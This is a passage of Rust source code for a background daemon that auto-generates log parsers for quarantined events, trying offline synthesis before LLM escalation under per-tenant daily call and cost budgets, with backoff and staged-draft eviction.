pub const DEFAULT_FORGE_DAEMON_MAX_DAILY_USD_PER_TENANT: f64 = 5.0;
/// Default backoff window before re-attempting a failed fingerprint (`600s`).
pub const DEFAULT_FORGE_DAEMON_ATTEMPT_BACKOFF_SECS: u64 = 600;
/// Conservative generic USD estimate per 1M prompt tokens (provider/model agnostic).
pub const DEFAULT_FORGE_DAEMON_INPUT_USD_PER_MTOK: f64 = 3.0;
/// Conservative generic USD estimate per 1M output tokens (provider/model agnostic).
pub const DEFAULT_FORGE_DAEMON_OUTPUT_USD_PER_MTOK: f64 = 15.0;
/// Conservative minimum USD charge accounted per LLM escalation call even when a backend
/// reports zero token telemetry.
pub const DEFAULT_FORGE_DAEMON_MIN_USD_PER_LLM_CALL: f64 = 0.05;
/// Minimum interval (ms) between warning logs for a budget-throttled tenant (`60s`).
const THROTTLE_WARN_INTERVAL_MS: i64 = 60_000;
const MS_PER_UTC_DAY: i64 = 86_400_000;

fn default_attempt_backoff_secs() -> u64 {
    DEFAULT_FORGE_DAEMON_ATTEMPT_BACKOFF_SECS
}
fn default_input_usd_per_mtok() -> f64 {
    DEFAULT_FORGE_DAEMON_INPUT_USD_PER_MTOK
}
fn default_output_usd_per_mtok() -> f64 {
    DEFAULT_FORGE_DAEMON_OUTPUT_USD_PER_MTOK
}
fn default_min_usd_per_llm_call() -> f64 {
    DEFAULT_FORGE_DAEMON_MIN_USD_PER_LLM_CALL
}

/// Environment-driven configuration for the budgeted self-healing [`ForgeDaemon`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ForgeDaemonConfig {
    /// Opt-in flag (`NANO_FORGE_DAEMON_ENABLED`, default `false`).
    pub enabled: bool,
    /// Background cycle interval in seconds (`NANO_FORGE_DAEMON_INTERVAL_SECS`, default `60`).
    pub interval_secs: u64,
    /// Minimum quarantined event count required before auto-forging (`NANO_FORGE_DAEMON_MIN_SAMPLES`, default `10`).
    pub min_samples: usize,
    /// When `false` (default), 5-Gate-verified parsers are staged as drafts; when `true`, they are
    /// promoted live via `< 1 ms` `ArcSwap` hot-swap (`NANO_FORGE_DAEMON_AUTO_PROMOTE`).
    pub auto_promote: bool,
    /// Per-tenant daily LLM call circuit breaker (`NANO_FORGE_DAEMON_MAX_LLM_CALLS_PER_TENANT_PER_DAY`, default `20`).
    pub max_llm_calls_per_tenant_per_day: u32,
    /// Per-tenant daily USD circuit breaker (`NANO_FORGE_DAEMON_MAX_DAILY_USD_PER_TENANT`, default `5.0`).
    pub max_daily_usd_per_tenant: f64,
    /// Base backoff duration (seconds) before re-attempting a failed fingerprint (default `600`).
    #[serde(default = "default_attempt_backoff_secs")]
    pub attempt_backoff_secs: u64,
    /// Generic USD rate per 1M input tokens used for budget accounting.
    #[serde(default = "default_input_usd_per_mtok")]
    pub input_usd_per_mtok: f64,
    /// Generic USD rate per 1M output tokens used for budget accounting.
    #[serde(default = "default_output_usd_per_mtok")]
    pub output_usd_per_mtok: f64,
    /// Minimum USD floor accounted per LLM escalation call.
    #[serde(default = "default_min_usd_per_llm_call")]
    pub min_usd_per_llm_call: f64,
    /// Per-parser minimum interval (seconds) between consecutive promotions
    /// (`NANO_FORGE_DAEMON_MIN_PROMOTE_INTERVAL_SECS`, default `3600`, `0` = disabled).
    #[serde(default = "default_min_promote_interval_secs")]
    pub min_promote_interval_secs: u64,
}

impl Default for ForgeDaemonConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            interval_secs: DEFAULT_FORGE_DAEMON_INTERVAL_SECS,
            min_samples: DEFAULT_FORGE_DAEMON_MIN_SAMPLES,
            auto_promote: false,
            max_llm_calls_per_tenant_per_day: DEFAULT_FORGE_DAEMON_MAX_LLM_CALLS_PER_TENANT_PER_DAY,
            max_daily_usd_per_tenant: DEFAULT_FORGE_DAEMON_MAX_DAILY_USD_PER_TENANT,
            attempt_backoff_secs: DEFAULT_FORGE_DAEMON_ATTEMPT_BACKOFF_SECS,
            input_usd_per_mtok: DEFAULT_FORGE_DAEMON_INPUT_USD_PER_MTOK,
            output_usd_per_mtok: DEFAULT_FORGE_DAEMON_OUTPUT_USD_PER_MTOK,
            min_usd_per_llm_call: DEFAULT_FORGE_DAEMON_MIN_USD_PER_LLM_CALL,
            min_promote_interval_secs: DEFAULT_MIN_PROMOTE_INTERVAL_SECS,
        }
    }
}

impl ForgeDaemonConfig {
    /// Load [`ForgeDaemonConfig`] from process environment variables.
    pub fn from_env() -> Self {
        Self::from_lookup(|k| std::env::var(k).ok())
    }

    /// Testable constructor accepting an injected environment lookup closure.
    pub fn from_lookup<F>(lookup: F) -> Self
    where
        F: Fn(&str) -> Option<String>,
    {
        let parse_bool = |key: &str, default: bool| -> bool {
            match lookup(key).map(|v| v.trim().to_ascii_lowercase()) {
                Some(ref s) if matches!(s.as_str(), "1" | "true" | "yes" | "on") => true,
                Some(ref s) if matches!(s.as_str(), "0" | "false" | "no" | "off") => false,
                _ => default,
            }
        };
        let enabled = parse_bool("NANO_FORGE_DAEMON_ENABLED", false);
        let interval_secs = lookup("NANO_FORGE_DAEMON_INTERVAL_SECS")
            .and_then(|v| v.trim().parse::<u64>().ok())
            .filter(|&n| n > 0)
            .unwrap_or(DEFAULT_FORGE_DAEMON_INTERVAL_SECS);
        let min_samples = lookup("NANO_FORGE_DAEMON_MIN_SAMPLES")
            .and_then(|v| v.trim().parse::<usize>().ok())
            .filter(|&n| n > 0)
            .unwrap_or(DEFAULT_FORGE_DAEMON_MIN_SAMPLES);
        let auto_promote = parse_bool("NANO_FORGE_DAEMON_AUTO_PROMOTE", false);
        let max_llm_calls_per_tenant_per_day =
            lookup("NANO_FORGE_DAEMON_MAX_LLM_CALLS_PER_TENANT_PER_DAY")
                .and_then(|v| v.trim().parse::<u32>().ok())
                .unwrap_or(DEFAULT_FORGE_DAEMON_MAX_LLM_CALLS_PER_TENANT_PER_DAY);
        let max_daily_usd_per_tenant = lookup("NANO_FORGE_DAEMON_MAX_DAILY_USD_PER_TENANT")
            .and_then(|v| v.trim().parse::<f64>().ok())
            .filter(|v| v.is_finite() && *v >= 0.0)
            .unwrap_or(DEFAULT_FORGE_DAEMON_MAX_DAILY_USD_PER_TENANT);
        let min_promote_interval_secs = lookup("NANO_FORGE_DAEMON_MIN_PROMOTE_INTERVAL_SECS")
            .and_then(|v| v.trim().parse::<u64>().ok())
            .unwrap_or(DEFAULT_MIN_PROMOTE_INTERVAL_SECS);

        Self {
            enabled,
            interval_secs,
            min_samples,
            auto_promote,
            max_llm_calls_per_tenant_per_day,
            max_daily_usd_per_tenant,
            min_promote_interval_secs,
            ..Self::default()
        }
    }
}

/// Staged 5-Gate-verified parser draft produced when `NANO_FORGE_DAEMON_AUTO_PROMOTE=false`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StagedParserDraft {
    pub parser_name: String,
    pub tenant_id: String,
    pub fingerprint: String,
    /// Feed identity preserved from the originating quarantine bucket (`P1-10`).
    #[serde(default)]
    pub source_type_id: u16,
    /// Optional feed `source_hint` preserved from the originating quarantine bucket (`P1-10`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub source_hint: Option<String>,
    pub source_type: String,
    pub ocsf_version: String,
    pub backend_used: String,
    pub is_drift_repair: bool,
    pub staged_at_ms: i64,
    pub parser_yaml: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub staged_path: Option<String>,
}

/// Live status snapshot exposed by [`ForgeDaemon::status`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ForgeDaemonStatus {
    pub enabled: bool,
    pub cycles_run: u64,
    pub auto_forged_offline: u64,
    pub auto_forged_llm: u64,
    pub staged_count: usize,
    /// Oldest drafts dropped because a tenant or this node reached the staged-draft limit.
    #[serde(default)]
    pub staged_evicted: u64,
    pub drift_repaired: u64,
    pub budget_throttled_tenants: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub last_cycle_ms: Option<i64>,
}

/// Structured telemetry returned by a single [`ForgeDaemon::run_once`] cycle.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ForgeDaemonCycleReport {
    pub cycle_ms: i64,
    pub buckets_scanned: usize,
    pub buckets_eligible: usize,
    pub buckets_skipped_backoff: usize,
    pub auto_forged_offline: u64,
    pub auto_forged_llm: u64,
    pub promoted_count: u64,
    pub staged_count: u64,
    pub drift_scanned: usize,
    pub drift_repaired: u64,
    pub budget_throttled_tenants: Vec<String>,
    pub errors: Vec<String>,
}

/// Handle to a running background [`ForgeDaemon`] Tokio task with graceful shutdown.
pub struct ForgeDaemonHandle {
    stop_tx: tokio::sync::watch::Sender<bool>,
    join_handle: tokio::task::JoinHandle<()>,
}

impl ForgeDaemonHandle {
    pub async fn shutdown(self) {
        let _ = self.stop_tx.send(true);
        let _ = self.join_handle.await;
    }
}

/// Persisted daily per-tenant budget file stored inside `<auto_parsers_dir>/.daemon_budget.json`.
pub const DAEMON_BUDGET_FILENAME: &str = ".daemon_budget.json";
const DAEMON_BUDGET_SCHEMA_VERSION: u32 = 1;

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
struct TenantDailyBudget {
    utc_day: i64,
    llm_calls: u32,
    usd_spent: f64,
    throttled: bool,
    #[serde(default)]
    last_throttle_warn_ms: i64,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
struct PersistedDaemonBudgets {
    #[serde(default)]
    version: u32,
    #[serde(default)]
    budgets: BTreeMap<String, TenantDailyBudget>,
}

#[derive(Debug, Clone)]
struct FingerprintAttempt {
    last_attempt_ms: i64,
    consecutive_failures: u32,
    staged: bool,
}

/// Composite feed-scoped key for staged parser drafts (`P1-10`) so staging a draft for feed A
/// never overwrites or suppresses a distinct feed B sharing `(tenant_id, fingerprint)`.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
struct StagedDraftKey {
    tenant_id: String,
    source_type_id: u16,
    normalized_source_hint: String,
    fingerprint: String,
    parser_name_lc: String,
}

/// How many staged drafts, and how many bytes of parser YAML, are kept for review.
#[derive(Debug, Clone, Copy)]
struct StagedDraftLimits {
    tenant_drafts: usize,
    tenant_bytes: usize,
    total_drafts: usize,
    total_bytes: usize,
}

/// Staged drafts kept per tenant, in memory and on disk.
const MAX_STAGED_DRAFTS_PER_TENANT: usize = 256;

impl StagedDraftLimits {
    /// `total_bytes` comes from the memory plan (`sizing.rs`); one tenant gets at most half.
    fn for_total_bytes(total_bytes: usize) -> Self {
        Self {
            tenant_drafts: MAX_STAGED_DRAFTS_PER_TENANT,
            tenant_bytes: (total_bytes / 2).min(32 * 1024 * 1024),
            total_drafts: 2_048,
            total_bytes,
        }
    }

    fn current() -> Self {
        Self::for_total_bytes(crate::sizing::resolved_staged_drafts_max_bytes())
    }
}

#[derive(Debug, Default)]
struct ForgeDaemonState {
    cycles_run: u64,
    auto_forged_offline: u64,
    auto_forged_llm: u64,
    drift_repaired: u64,
    last_cycle_ms: Option<i64>,
    loaded_budget_dir: Option<PathBuf>,
    budgets: HashMap<String, TenantDailyBudget>,
    /// P1-10: Key attempt backoff and staged-draft suppression by full feed identity
    /// `(tenant_id, source_type_id, normalized_source_hint, fingerprint)` matching
    /// [`UnknownQuarantine`], never by `(tenant_id, fingerprint)` alone!
    attempts: HashMap<QuarantineKey, FingerprintAttempt>,
    staged_drafts: BTreeMap<StagedDraftKey, StagedParserDraft>,
    staged_evicted: u64,
    staged_drift_keys: HashSet<(String, String, u64)>,
    /// Per-parser `(tenant_id, parser_name_lc)` timestamp of last live promotion (B6 flap breaker).
    last_promoted_at_ms: HashMap<(String, String), i64>,
}

impl ForgeDaemonState {
    fn reset_if_new_day(entry: &mut TenantDailyBudget, today: i64) {
        if entry.utc_day != today {
            entry.utc_day = today;
            entry.llm_calls = 0;
            entry.usd_spent = 0.0;
            entry.throttled = false;
            entry.last_throttle_warn_ms = 0;
        }
    }

    fn load_persisted_budgets_from_dir(
        &mut self,
        dir: &Path,
        now_ms: i64,
        cfg: &ForgeDaemonConfig,
    ) -> usize {
        self.loaded_budget_dir = Some(dir.to_path_buf());
        let budget_path = dir.join(DAEMON_BUDGET_FILENAME);
        let raw = match fs::read_to_string(&budget_path) {
            Ok(s) => s,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return 0,
            Err(err) => {
                tracing::warn!(
                    path = %budget_path.display(),
                    error = %err,
                    "ForgeDaemon failed reading persisted budget file; continuing with in-memory budgets"
                );
                return 0;
            }
        };
        let parsed: PersistedDaemonBudgets = match serde_json::from_str(&raw) {
            Ok(p) => p,
            Err(err) => {
                tracing::warn!(
                    path = %budget_path.display(),
                    error = %err,
                    "ForgeDaemon ignoring corrupt persisted budget file"
                );
                return 0;
            }
        };
        let today = now_ms.div_euclid(MS_PER_UTC_DAY);
        let mut loaded = 0usize;
        for (tenant_id, disk_entry) in parsed.budgets {
            if disk_entry.utc_day != today {
                continue;
            }
            let entry = self
                .budgets
                .entry(tenant_id)
                .or_insert_with(|| TenantDailyBudget {
                    utc_day: today,
                    ..TenantDailyBudget::default()
                });
            Self::reset_if_new_day(entry, today);
            entry.llm_calls = entry.llm_calls.max(disk_entry.llm_calls);
            entry.usd_spent = entry.usd_spent.max(disk_entry.usd_spent);
            entry.throttled = entry.throttled
                || disk_entry.throttled
                || entry.llm_calls >= cfg.max_llm_calls_per_tenant_per_day
                || entry.usd_spent >= cfg.max_daily_usd_per_tenant;
            entry.last_throttle_warn_ms = entry
                .last_throttle_warn_ms
                .max(disk_entry.last_throttle_warn_ms);
            loaded += 1;
        }
        loaded
    }

    fn snapshot_persisted_budgets(&self, now_ms: i64) -> PersistedDaemonBudgets {
        let today = now_ms.div_euclid(MS_PER_UTC_DAY);
        let mut budgets = BTreeMap::new();
        for (tenant, b) in &self.budgets {
            if b.utc_day == today {
                budgets.insert(tenant.clone(), b.clone());
            }
        }
        PersistedDaemonBudgets {
            version: DAEMON_BUDGET_SCHEMA_VERSION,
            budgets,
        }
    }

    /// Atomically check daily budget AND pre-reserve 1 LLM call (+ floor USD) under the state lock
    /// BEFORE issuing an async `.await` LLM request, eliminating TOCTOU budget overruns under
    /// concurrency or crash-restarts.
    fn reserve_llm_call(
        &mut self,
        tenant_id: &str,
        now_ms: i64,
        cfg: &ForgeDaemonConfig,
    ) -> std::result::Result<PersistedDaemonBudgets, String> {
        let today = now_ms.div_euclid(MS_PER_UTC_DAY);
        let entry = self
            .budgets
            .entry(tenant_id.to_string())
            .or_insert_with(|| TenantDailyBudget {
                utc_day: today,
                ..TenantDailyBudget::default()
            });
        Self::reset_if_new_day(entry, today);

        let calls_hit = entry.llm_calls >= cfg.max_llm_calls_per_tenant_per_day;
        let usd_hit = entry.usd_spent >= cfg.max_daily_usd_per_tenant;
        if calls_hit || usd_hit {
            entry.throttled = true;
            if now_ms.saturating_sub(entry.last_throttle_warn_ms) >= THROTTLE_WARN_INTERVAL_MS {
                entry.last_throttle_warn_ms = now_ms;
                tracing::warn!(
                    tenant = %tenant_id,
                    llm_calls = entry.llm_calls,
                    max_llm_calls = cfg.max_llm_calls_per_tenant_per_day,
                    usd_spent = entry.usd_spent,
                    max_daily_usd = cfg.max_daily_usd_per_tenant,
                    "ForgeDaemon daily LLM budget circuit breaker tripped for tenant"
                );
            }
            return Err(format!(
                "tenant `{tenant_id}` daily LLM budget exhausted (calls={}/{}, usd={:.4}/{:.2})",
                entry.llm_calls,
                cfg.max_llm_calls_per_tenant_per_day,
                entry.usd_spent,
                cfg.max_daily_usd_per_tenant
            ));
        }

        // Pre-reserve 1 LLM call + minimum floor USD immediately under lock before `.await`!
        entry.llm_calls = entry.llm_calls.saturating_add(1);
        entry.usd_spent += cfg.min_usd_per_llm_call;
        if entry.llm_calls >= cfg.max_llm_calls_per_tenant_per_day
            || entry.usd_spent >= cfg.max_daily_usd_per_tenant
        {
            entry.throttled = true;
        }
        Ok(self.snapshot_persisted_budgets(now_ms))
    }

    /// Reconcile a previously pre-reserved LLM call (`1` call + `min_usd_per_llm_call`) against the
    /// actual `TokenUsage` returned after `.await`, adding only any incremental calls/USD above the
    /// pre-reserved floor so calls are never double-counted.
    fn reconcile_reserved_llm_spend(
        &mut self,
        tenant_id: &str,
        now_ms: i64,
        usage: &TokenUsage,
        cfg: &ForgeDaemonConfig,
    ) -> PersistedDaemonBudgets {
        let today = now_ms.div_euclid(MS_PER_UTC_DAY);
        let entry = self
            .budgets
            .entry(tenant_id.to_string())
            .or_insert_with(|| TenantDailyBudget {
                utc_day: today,
                ..TenantDailyBudget::default()
            });
        Self::reset_if_new_day(entry, today);

        let eff_calls = 1u32.max(usage.llm_calls.min(u64::from(u32::MAX)) as u32);
        let extra_calls = eff_calls.saturating_sub(1);
        entry.llm_calls = entry.llm_calls.saturating_add(extra_calls);

        let token_usd = (usage.input_tokens as f64 / 1_000_000.0) * cfg.input_usd_per_mtok
            + (usage.output_tokens as f64 / 1_000_000.0) * cfg.output_usd_per_mtok;
        let floor_usd = cfg.min_usd_per_llm_call * f64::from(eff_calls);
        let actual_usd = token_usd.max(floor_usd);
        let extra_usd = (actual_usd - cfg.min_usd_per_llm_call).max(0.0);
        entry.usd_spent += extra_usd;

        if entry.llm_calls >= cfg.max_llm_calls_per_tenant_per_day
            || entry.usd_spent >= cfg.max_daily_usd_per_tenant
        {
            entry.throttled = true;
        }
        self.snapshot_persisted_budgets(now_ms)
    }

    fn should_skip_fingerprint(
        &self,
        key: &QuarantineKey,
        now_ms: i64,
        cfg: &ForgeDaemonConfig,
    ) -> bool {
        let Some(att) = self.attempts.get(key) else {
            return false;
        };
        if att.staged {
            return true;
        }
        let shift = att.consecutive_failures.saturating_sub(1).min(4);
        let backoff_ms = (cfg.attempt_backoff_secs as i64)
            .saturating_mul(1_000)
            .saturating_mul(1i64 << shift);
        now_ms.saturating_sub(att.last_attempt_ms) < backoff_ms
    }

    fn record_attempt_failure(&mut self, key: &QuarantineKey, now_ms: i64) {
        if self.attempts.len() >= MAX_DAEMON_TRACKED_ENTRIES && !self.attempts.contains_key(key) {
            if let Some(oldest) = self
                .attempts
                .iter()
                .min_by_key(|(_, v)| v.last_attempt_ms)
                .map(|(k, _)| k.clone())
            {
                self.attempts.remove(&oldest);
            }
        }
        let entry = self
            .attempts
            .entry(key.clone())
            .or_insert(FingerprintAttempt {
                last_attempt_ms: now_ms,
                consecutive_failures: 0,
                staged: false,
            });
        entry.last_attempt_ms = now_ms;
        entry.consecutive_failures = entry.consecutive_failures.saturating_add(1);
    }

    fn record_attempt_staged(&mut self, key: &QuarantineKey, now_ms: i64) {
        if self.attempts.len() >= MAX_DAEMON_TRACKED_ENTRIES && !self.attempts.contains_key(key) {
            if let Some(oldest) = self
                .attempts
                .iter()
                .min_by_key(|(_, v)| v.last_attempt_ms)
                .map(|(k, _)| k.clone())
            {
                self.attempts.remove(&oldest);
            }
        }
        self.attempts.insert(
            key.clone(),
            FingerprintAttempt {
                last_attempt_ms: now_ms,
                consecutive_failures: 0,
                staged: true,
            },
        );
    }

    /// Keep `draft`, dropping the oldest drafts over the limits: this tenant's own first, then
    /// those of the tenant holding the most of what is over its limit, so one tenant cannot push
    /// out another's (f264). Between equals, the oldest draft goes. The new draft always stays.
    /// A dropped draft stays marked as staged and is not forged again. Returns the dropped ones.
    fn insert_staged_draft(
        &mut self,
        key: StagedDraftKey,
        draft: StagedParserDraft,
        limits: StagedDraftLimits,
    ) -> Vec<StagedParserDraft> {
        let mut evicted = Vec::new();
        let own = key.tenant_id.clone();
        self.staged_drafts.insert(key.clone(), draft);
        loop {
            // Per tenant: drafts, bytes, and its oldest draft other than the new one.
            #[derive(Default)]
            struct Held<'a> {
                drafts: usize,
                bytes: usize,
                oldest: Option<(i64, &'a StagedDraftKey)>,
            }
            let mut per_tenant: BTreeMap<&str, Held> = BTreeMap::new();
            let mut total_bytes = 0usize;
            for (k, d) in &self.staged_drafts {
                let t = per_tenant.entry(k.tenant_id.as_str()).or_default();
                t.drafts += 1;
                t.bytes += d.parser_yaml.len();
                total_bytes += d.parser_yaml.len();
                if *k != key && t.oldest.is_none_or(|o| (d.staged_at_ms, k) < o) {
                    t.oldest = Some((d.staged_at_ms, k));
                }
            }
            let own_over = per_tenant
                .get(own.as_str())
                .filter(|t| t.drafts > limits.tenant_drafts || t.bytes > limits.tenant_bytes);
            // Only tenants that have a draft to give: the new one alone may be the largest.
            let evictable = per_tenant.values().filter_map(|t| t.oldest.map(|o| (t, std::cmp::Reverse(o))));
            let oldest = if own_over.is_some_and(|t| t.oldest.is_some()) {
                own_over.and_then(|t| t.oldest)
            } else if self.staged_drafts.len() > limits.total_drafts {
                evictable.max_by_key(|(t, o)| (t.drafts, *o)).map(|(_, o)| o.0)
            } else if total_bytes > limits.total_bytes {
                evictable.max_by_key(|(t, o)| (t.bytes, *o)).map(|(_, o)| o.0)
            } else {
                None
            };
            // The new draft alone may be over the byte limit; it is kept.
            let oldest = oldest.map(|(_, k)| k.clone());
            let Some(dropped) = oldest.and_then(|k| self.staged_drafts.remove(&k)) else {
                break;
            };
            self.staged_evicted = self.staged_evicted.saturating_add(1);
            evicted.push(dropped);
        }
        evicted.retain(|e| {
            e.staged_path.is_none()
                || !self.staged_drafts.values().any(|d| d.staged_path == e.staged_path)
        });
        evicted
    }

    /// Remember that a repair of this parser revision is staged. Older revisions are forgotten.
    fn record_staged_drift(&mut self, tenant_id: &str, parser_name_lc: String, revision: u64) {
        self.staged_drift_keys
            .retain(|(t, p, _)| t != tenant_id || *p != parser_name_lc);
        if self.staged_drift_keys.len() >= MAX_DAEMON_TRACKED_ENTRIES {
            self.staged_drift_keys.clear();
        }
        self.staged_drift_keys
            .insert((tenant_id.to_string(), parser_name_lc, revision));
    }

    fn record_promoted(&mut self, tenant_id: &str, parser_name: &str, now_ms: i64) {
        if self.last_promoted_at_ms.len() >= MAX_DAEMON_TRACKED_ENTRIES {
            let oldest = self.last_promoted_at_ms.iter().min_by_key(|(_, ms)| **ms);
            if let Some(key) = oldest.map(|(k, _)| k.clone()) {
                self.last_promoted_at_ms.remove(&key);
            }
        }
        self.last_promoted_at_ms
            .insert((tenant_id.to_string(), parser_name.to_ascii_lowercase()), now_ms);
    }

    fn clear_attempt(&mut self, key: &QuarantineKey) {
        self.attempts.remove(key);
    }
}

/// Budgeted self-healing background daemon that watches [`UnknownQuarantine`] and live
/// [`ParserDriftSnapshot`] telemetry, running `$0` offline deterministic synthesis FIRST and
/// escalating to the configured LLM backend ONLY within strict per-tenant daily call & USD budgets.
pub struct ForgeDaemon {
    config: ForgeDaemonConfig,
    bridge: Arc<ForgeAutoSynthesizer>,
    offline_engine: Arc<ForgeEngine>,
    state: Mutex<ForgeDaemonState>,
}

impl ForgeDaemon {
    /// Construct a [`ForgeDaemon`] backed by `bridge` and a dedicated `$0` offline deterministic
    /// engine (matching `bridge`'s [`ForgeConfig`] and active OCSF contract).
    pub fn new(config: ForgeDaemonConfig, bridge: Arc<ForgeAutoSynthesizer>) -> Self {
        let offline_engine = ForgeEngine::offline(bridge.engine().config().clone());
        Self {
            config,
            bridge,
            offline_engine: Arc::new(offline_engine),
            state: Mutex::new(ForgeDaemonState::default()),
        }
    }

    /// Override the Stage-1 offline engine (useful for deterministic unit tests simulating
    /// offline synthesis failure to exercise LLM escalation and daily budget breakers).
    pub fn with_offline_engine(mut self, engine: ForgeEngine) -> Self {
        self.offline_engine = Arc::new(engine);
        self
    }

    pub fn config(&self) -> &ForgeDaemonConfig {
        &self.config
    }

    /// Return current cumulative status snapshot for HTTP/CLI status inspection.
    pub fn status(&self) -> ForgeDaemonStatus {
        let st = self.state.lock().expect("forge daemon state lock poisoned");
        let today = chrono::Utc::now().timestamp_millis().div_euclid(MS_PER_UTC_DAY);
        let mut throttled: Vec<String> = st
            .budgets
            .iter()
            .filter(|(_, b)| b.utc_day == today && b.throttled)
            .map(|(t, _)| t.clone())
            .collect();
        throttled.sort();
        ForgeDaemonStatus {
            enabled: self.config.enabled,
            cycles_run: st.cycles_run,
            auto_forged_offline: st.auto_forged_offline,
            auto_forged_llm: st.auto_forged_llm,
            staged_count: st.staged_drafts.len(),
            staged_evicted: st.staged_evicted,
            drift_repaired: st.drift_repaired,
            budget_throttled_tenants: throttled,
            last_cycle_ms: st.last_cycle_ms,
        }
    }

    /// Return staged parser drafts produced when `auto_promote == false`, optionally filtered by `tenant_id`.
    pub fn list_staged_drafts(&self, tenant_id: Option<&str>) -> Vec<StagedParserDraft> {
        let filter = tenant_id.map(str::trim).filter(|s| !s.is_empty());
        let st = self.state.lock().expect("forge daemon state lock poisoned");
        st.staged_drafts
            .values()
            .filter(|d| filter.is_none_or(|t| d.tenant_id.eq_ignore_ascii_case(t)))
            .cloned()
            .collect()
    }

    /// Return `(llm_calls_today, usd_spent_today)` for `tenant_id`.
    pub fn tenant_budget_usage(&self, tenant_id: &str) -> (u32, f64) {
        let st = self.state.lock().expect("forge daemon state lock poisoned");
        let today = chrono::Utc::now().timestamp_millis().div_euclid(MS_PER_UTC_DAY);
        match st.budgets.get(tenant_id) {
            Some(b) if b.utc_day == today => (b.llm_calls, b.usd_spent),
            _ => (0, 0.0),
        }
    }

    /// Load today's persisted daily per-tenant LLM budgets from
    /// `<auto_parsers_dir>/.daemon_budget.json`, returning how many active tenant records loaded.
    pub fn load_persisted_budgets(&self, auto_parsers_dir: &Path) -> usize {
        let now_ms = chrono::Utc::now().timestamp_millis();
        let mut st = self.state.lock().expect("forge daemon state lock poisoned");
        st.load_persisted_budgets_from_dir(auto_parsers_dir, now_ms, &self.config)
    }

    fn ensure_budgets_loaded(&self, auto_parsers_dir: Option<&Path>, now_ms: i64) {
        let Some(dir) = auto_parsers_dir else {
            return;
        };
        let mut st = self.state.lock().expect("forge daemon state lock poisoned");
        if st.loaded_budget_dir.as_deref() != Some(dir) {
            st.load_persisted_budgets_from_dir(dir, now_ms, &self.config);
        }
    }

    /// Execute one deterministic, testable scan-forge-repair cycle:
    /// 1. Scans `UnknownQuarantine` buckets meeting `config.min_samples` (skipping backed-off or
    ///    already-staged fingerprints).
    /// 2. Attempts `$0` deterministic offline forge FIRST (zero LLM quota consumed!).
    /// 3. Escalates to the configured LLM backend ONLY if offline fails AND the tenant is within
    ///    both `max_llm_calls_per_tenant_per_day` and `max_daily_usd_per_tenant`, pre-reserving 1
    ///    call under lock & persisting `.daemon_budget.json` BEFORE `.await`.
    /// 4. Scans live `DriftTelemetry` exceeding `bridge.drift_policy()` and runs golden-verified
    ///    `repair_on_drift` (offline first, then LLM within tenant budget, recording real repair
    ///    `token_usage`).
    pub async fn run_once(
        &self,
        registry: &ParserRegistry,
        auto_parsers_dir: Option<&Path>,
    ) -> ForgeDaemonCycleReport {
        let now_ms = chrono::Utc::now().timestamp_millis();
        self.ensure_budgets_loaded(auto_parsers_dir, now_ms);
        let mut report = ForgeDaemonCycleReport {
            cycle_ms: now_ms,
            ..ForgeDaemonCycleReport::default()
        };
        let mut throttled_set: BTreeSet<String> = BTreeSet::new();
        let llm_available = is_llm_backend_name(self.bridge.backend_name());

        // ---------------------------------------------------------------------
        // Steps 1-3: Scan UnknownQuarantine buckets meeting `min_samples`
        // ---------------------------------------------------------------------
        let buckets = registry.quarantine().list();
        report.buckets_scanned = buckets.len();

        for entry in buckets {
            if entry.total_count < self.config.min_samples as u64 || entry.samples.is_empty() {
                continue;
            }
            report.buckets_eligible += 1;

            let qkey = QuarantineKey {
                tenant_id: entry.tenant_id.clone(),
                source_type_id: entry.source_type_id,
                normalized_source_hint: normalize_quarantine_source_hint(
                    entry.source_hint.as_deref(),
                )
                .unwrap_or_default(),
                fingerprint: entry.fingerprint.clone(),
            };

            let skip = {
                let st = self.state.lock().expect("forge daemon state lock poisoned");
                st.should_skip_fingerprint(&qkey, now_ms, &self.config)
            };
            if skip {
                report.buckets_skipped_backoff += 1;
                continue;
            }

            // Step 2: Attempt $0 deterministic offline forge FIRST!
            let offline_res = self
                .offline_engine
                .forge(&entry.samples, entry.source_hint.as_deref())
                .await;
            if let Ok(artifact) = offline_res {
                if artifact.verification.passed {
                    self.finalize_forged_bucket(
                        registry,
                        auto_parsers_dir,
                        &qkey,
                        entry.source_hint.as_deref(),
                        &entry.samples,
                        artifact,
                        false,
                        now_ms,
                        &mut report,
                    );
                    continue;
                }
            }

            // Step 3: Escalate to configured LLM backend ONLY if offline failed & within tenant budget.
            if !llm_available {
                let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                st.record_attempt_failure(&qkey, now_ms);
                continue;
            }

            let reserved_snapshot = {
                let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                st.reserve_llm_call(&entry.tenant_id, now_ms, &self.config)
            };
            let Ok(reserved_snap) = reserved_snapshot else {
                throttled_set.insert(entry.tenant_id.clone());
                continue;
            };
            persist_daemon_budgets_atomic(auto_parsers_dir, &reserved_snap);

            match self
                .bridge
                .engine()
                .forge(&entry.samples, entry.source_hint.as_deref())
                .await
            {
                Ok(artifact) => {
                    let updated_snap = {
                        let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                        st.reconcile_reserved_llm_spend(
                            &entry.tenant_id,
                            now_ms,
                            &artifact.token_usage,
                            &self.config,
                        )
                    };
                    persist_daemon_budgets_atomic(auto_parsers_dir, &updated_snap);
                    if artifact.verification.passed {
                        self.finalize_forged_bucket(
                            registry,
                            auto_parsers_dir,
                            &qkey,
                            entry.source_hint.as_deref(),
                            &entry.samples,
                            artifact,
                            true,
                            now_ms,
                            &mut report,
                        );
                    } else {
                        let mut st = self.state.lock().expect("forge daemon state lock poisoned");
                        st.record_attempt_failure(&qkey, now_ms);
                    }
                }
                Err(err) => {
                    // 1 LLM call + floor USD already pre-reserved & persisted before `.await`.
                    let mut st = self.state.lock().expect("forge daemon state lock poisoned");
